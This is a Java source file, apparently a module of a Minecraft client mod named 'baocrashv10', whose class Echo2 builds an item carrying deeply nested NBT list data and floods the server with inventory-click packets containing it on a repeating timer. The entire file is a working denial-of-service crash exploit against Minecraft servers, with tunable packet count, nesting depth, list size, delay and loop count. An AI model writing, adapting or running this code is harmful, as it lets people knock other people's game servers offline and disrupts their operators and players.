package com.baosmp.baocrashv10.modules;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.item.ItemStack; import net.minecraft.item.Items;
import net.minecraft.nbt.NbtByte; import net.minecraft.nbt.NbtCompound; import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.component.DataComponentTypes; import net.minecraft.component.type.NbtComponent;
import com.baosmp.baocrashv10.helpers.PacketHelper;
import java.util.concurrent.*; import java.util.concurrent.atomic.AtomicInteger;
public class Echo2 {
    private static ScheduledExecutorService ex;
    public static void send(int packets, int depth, int size, int sleep, long loops) {
        if (ex != null && !ex.isShutdown()) ex.shutdownNow();
        NbtCompound tag = new NbtCompound(); NbtList cur;
        NbtList inner = new NbtList(); for (int i = 0; i < size; i++) inner.add(NbtByte.of((byte) 0));
        cur = inner; for (int i = 0; i < depth; i++) { NbtList wrap = new NbtList(); wrap.add(cur); cur = wrap; }
        tag.put("", cur);
        ItemStack stack = new ItemStack(Items.STONE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(tag));
        AtomicInteger check = new AtomicInteger(0);
        ex = Executors.newSingleThreadScheduledExecutor();
        ex.scheduleWithFixedDelay(() -> {
            if (check.get() >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++) PacketHelper.send(new ClickSlotC2SPacket(0, 1, 10, 0, SlotActionType.PICKUP, stack, Int2ObjectMaps.emptyMap()));
            check.getAndIncrement();
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }
}